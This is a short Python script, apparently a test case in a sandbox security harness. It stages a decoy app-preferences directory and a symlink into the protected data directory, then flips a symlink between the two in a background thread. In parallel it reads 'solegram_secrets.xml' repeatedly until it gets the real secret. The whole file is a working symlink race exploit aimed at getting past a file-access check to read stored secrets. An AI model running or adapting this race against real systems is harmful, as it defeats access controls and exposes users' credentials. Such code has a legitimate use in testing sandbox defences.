import os, threading
def run(ctx):
    d = os.path.join(ctx["roots"][1], "race")
    os.makedirs(os.path.join(d, "real", "shared_prefs"), exist_ok=True)
    open(os.path.join(d, "real", "shared_prefs", "solegram_secrets.xml"), "w").write("decoy")
    os.symlink(ctx["data_dir"], os.path.join(d, "evil"))     # a link to the data dir itself: allowed
    stop = []
    def flip():
        a, b, cur = os.path.join(d, "real"), os.path.join(d, "evil"), os.path.join(d, "cur")
        while not stop:
            for src in (a, b):
                try: os.symlink(src, cur + ".n"); os.rename(cur + ".n", cur)
                except Exception: pass
    t = threading.Thread(target=flip); t.start()
    target = os.path.join(d, "cur", "shared_prefs", "solegram_secrets.xml")
    n = 0
    try:
        for n in range(300000):
            try:
                data = open(target).read()
                if "KEY=secret" in data: return "won after %d tries: %s" % (n, data)
            except (FileNotFoundError, PermissionError, NotADirectoryError): pass
    finally:
        stop.append(1); t.join()
    return "no win"
